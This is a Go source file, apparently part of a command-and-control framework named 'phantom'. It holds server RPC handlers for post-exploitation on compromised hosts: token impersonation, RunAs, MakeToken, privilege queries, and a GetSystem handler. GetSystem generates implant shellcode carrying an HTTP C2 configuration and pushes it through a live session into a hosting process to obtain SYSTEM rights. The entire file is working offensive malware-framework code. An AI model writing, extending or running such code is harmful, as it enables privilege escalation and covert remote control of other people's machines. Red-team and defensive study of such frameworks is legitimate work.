package rpc


import (
	"context"
	"os"

	"github.com/cryptdefender3232/phantom/protobuf/clientpb"
	"github.com/cryptdefender3232/phantom/protobuf/commonpb"
	"github.com/cryptdefender3232/phantom/protobuf/phantompb"
	"github.com/cryptdefender3232/phantom/server/codenames"
	"github.com/cryptdefender3232/phantom/server/core"
	"github.com/cryptdefender3232/phantom/server/db"
	"github.com/cryptdefender3232/phantom/server/generate"
	"github.com/cryptdefender3232/phantom/util"

	"google.golang.org/grpc/codes"
	"google.golang.org/grpc/status"
	"google.golang.org/protobuf/proto"
)

func (rpc *Server) Impersonate(ctx context.Context, req *phantompb.ImpersonateReq) (*phantompb.Impersonate, error) {
	resp := &phantompb.Impersonate{Response: &commonpb.Response{}}
	err := rpc.GenericHandler(req, resp)
	if err != nil {
		return nil, err
	}
	return resp, nil
}

func (rpc *Server) RunAs(ctx context.Context, req *phantompb.RunAsReq) (*phantompb.RunAs, error) {
	resp := &phantompb.RunAs{Response: &commonpb.Response{}}
	err := rpc.GenericHandler(req, resp)
	if err != nil {
		return nil, err
	}
	return resp, nil
}

func (rpc *Server) RevToSelf(ctx context.Context, req *phantompb.RevToSelfReq) (*phantompb.RevToSelf, error) {
	resp := &phantompb.RevToSelf{Response: &commonpb.Response{}}
	err := rpc.GenericHandler(req, resp)
	if err != nil {
		return nil, err
	}
	return resp, nil
}

func (rpc *Server) CurrentTokenOwner(ctx context.Context, req *phantompb.CurrentTokenOwnerReq) (*phantompb.CurrentTokenOwner, error) {
	resp := &phantompb.CurrentTokenOwner{Response: &commonpb.Response{}}
	err := rpc.GenericHandler(req, resp)
	if err != nil {
		return nil, err
	}
	return resp, nil
}

func (rpc *Server) GetSystem(ctx context.Context, req *clientpb.GetSystemReq) (*phantompb.GetSystem, error) {
	var (
		shellcode []byte
		name      string
	)

	if req == nil || req.Request == nil {
		return nil, ErrMissingRequestField
	}

	session := core.Sessions.Get(req.Request.SessionID)
	if session == nil {
		return nil, ErrInvalidSessionID
	}

	httpC2Config, err := db.LoadHTTPC2ConfigByName(req.Config.HTTPC2ConfigName)
	if err != nil {
		return nil, rpcError(err)
	}

	if req.Name == "" {
		name, err = codenames.GetCodename()
		if err != nil {
			return nil, rpcError(err)
		}
	} else if err := util.AllowedName(name); err != nil {
		return nil, status.Error(codes.InvalidArgument, err.Error())
	} else {
		name = req.Name
	}

	shellcode, _, err = getPhantomShellcode(name)
	if err != nil {
		req.Config.Format = clientpb.OutputFormat_SHELLCODE
		req.Config.ObfuscateSymbols = false
		req.Config.IsShellcode = true
		req.Config.IsSharedLib = false
		req.Config.TemplateName = "phantom"
		if len(req.Config.Exports) == 0 {
			req.Config.Exports = []string{"StartW"}
		}
		build, err := generate.GenerateConfig(name, req.Config)
		if err != nil {
			return nil, rpcError(err)
		}
		shellcodePath, err := generate.PhantomShellcode(name, build, req.Config, httpC2Config.ImplantConfig)
		if err != nil {
			return nil, rpcError(err)
		}
		shellcode, _ = os.ReadFile(shellcodePath)
	}
	data, err := proto.Marshal(&phantompb.InvokeGetSystemReq{
		Data:           shellcode,
		HostingProcess: req.HostingProcess,
		Request:        req.GetRequest(),
	})
	if err != nil {
		return nil, rpcError(err)
	}

	timeout := rpc.getTimeout(req)
	data, err = session.Request(phantompb.MsgInvokeGetSystemReq, timeout, data)
	if err != nil {
		return nil, rpcError(err)
	}
	getSystem := &phantompb.GetSystem{}
	err = proto.Unmarshal(data, getSystem)
	if err != nil {
		return nil, rpcError(err)
	}
	return getSystem, nil
}

func (rpc *Server) MakeToken(ctx context.Context, req *phantompb.MakeTokenReq) (*phantompb.MakeToken, error) {
	resp := &phantompb.MakeToken{Response: &commonpb.Response{}}
	err := rpc.GenericHandler(req, resp)
	if err != nil {
		return nil, err
	}
	return resp, nil
}

func (rpc *Server) GetPrivs(ctx context.Context, req *phantompb.GetPrivsReq) (*phantompb.GetPrivs, error) {
	if req == nil || req.Request == nil {
		return nil, ErrMissingRequestField
	}

	sessionID := req.Request.SessionID

	resp := &phantompb.GetPrivs{Response: &commonpb.Response{}}
	err := rpc.GenericHandler(req, resp)
	if err != nil {
		return nil, err
	}

	if !req.Request.Async {
		session := core.Sessions.Get(sessionID)
		if session == nil {
			return nil, ErrInvalidSessionID
		}
		session.Integrity = resp.ProcessIntegrity
		core.Sessions.UpdateSession(session)
	}

	return resp, nil
}
